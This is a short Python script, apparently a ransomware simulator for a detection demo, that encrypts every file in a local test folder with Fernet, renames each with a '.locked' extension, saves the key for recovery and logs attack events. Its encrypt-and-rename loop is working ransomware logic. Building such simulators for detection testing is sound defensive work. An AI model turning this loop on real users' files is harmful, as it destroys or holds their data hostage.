import os
import time
from cryptography.fernet import Fernet

# -------- CONFIG -------- #
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TARGET_FOLDER = os.path.join(BASE_DIR, "../test_files")
KEY_FILE = os.path.join(BASE_DIR, "../logs/secret.key")
LOG_FILE = os.path.join(BASE_DIR, "../logs/detection.log")
EXTENSION = ".locked"
# ------------------------ #


def encrypt_file(file_path, fernet):
    with open(file_path, "rb") as f:
        data = f.read()

    encrypted_data = fernet.encrypt(data)

    with open(file_path, "wb") as f:
        f.write(encrypted_data)

    # ✅ LOG ENCRYPTION EVENT (CORRECT FILE)
    with open(LOG_FILE, "a") as log:
        log.write("[INFO] File encrypted\n")

    os.rename(file_path, file_path + EXTENSION)
    print(f"[ENCRYPTED] {os.path.basename(file_path)}")


def simulate_ransomware():
    # ✅ LOG ATTACK START TIME
    with open(LOG_FILE, "a") as log:
        log.write(f"[ATTACK_START] Attack started at {time.time()}\n")

    key = Fernet.generate_key()
    fernet = Fernet(key)

    # Save key for recovery
    with open(KEY_FILE, "wb") as kf:
        kf.write(key)

    print("[INFO] Encryption key saved for recovery")

    for filename in os.listdir(TARGET_FOLDER):
        file_path = os.path.join(TARGET_FOLDER, filename)

        if os.path.isfile(file_path) and not filename.endswith(EXTENSION):
            encrypt_file(file_path, fernet)
            time.sleep(1)  # slow down for detection demo


if __name__ == "__main__":
    simulate_ransomware()
